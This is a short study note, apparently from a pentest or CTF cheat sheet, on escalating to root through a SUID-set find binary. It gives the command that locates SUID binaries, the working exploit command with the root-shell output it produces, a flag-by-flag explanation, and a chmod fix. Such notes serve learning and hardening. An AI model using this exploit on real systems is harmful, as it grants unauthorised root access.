# SUID PrivEsc: find

# 1. Discovery
**Command used to find the SUID bit:**
```bash
find / -perm -4000 2>/dev/null | grep find
```

Expected output:
```text
/usr/bin/find
```
# 2. Exploitation
the exploit/abuse command:
```bash
find . -exec /bin/sh -p \; -quit
```
command output:

NO OUTPUT! SHELL SHOULD TURN ROOT:
```bash
normalwww-datashell:/$ find . -exec /bin/sh -p \; -quit      <-- shell change

rootshell# whoami             <-- shell change

root

rootshell#
```

# 3. Why it works

Breaking down the command: `find . -exec /bin/sh -p \; -quit`

*   **`find`** -> Uses the local search tool.
*   **`.`** -> Where to search: the entire current directory.
*   **`-exec /bin/sh`** -> Tells `find` to execute the `/bin/sh` binary. Because `find` has the SUID bit set, the shell it spawns inherits root privileges.
*   **`-p`** -> The most important flag. It tells `/bin/sh` to **preserve** the elevated privileges (EUID=0) instead of dropping them back to the standard user.
*   **`\;`** -> Escapes the semicolon so the shell doesn't intercept it. It tells `find`, "This is the end of the command you need to execute."
*   **`-quit`** -> Tells `find` to stop searching and exit immediately after executing the command once. Without this, `find` would try to spawn a shell for *every single file* in the directory, crashing the terminal.

# 4. Mitigation (How to fix it)

Remove the SUID bit:
```bash
chmod u-s /usr/bin/find
```
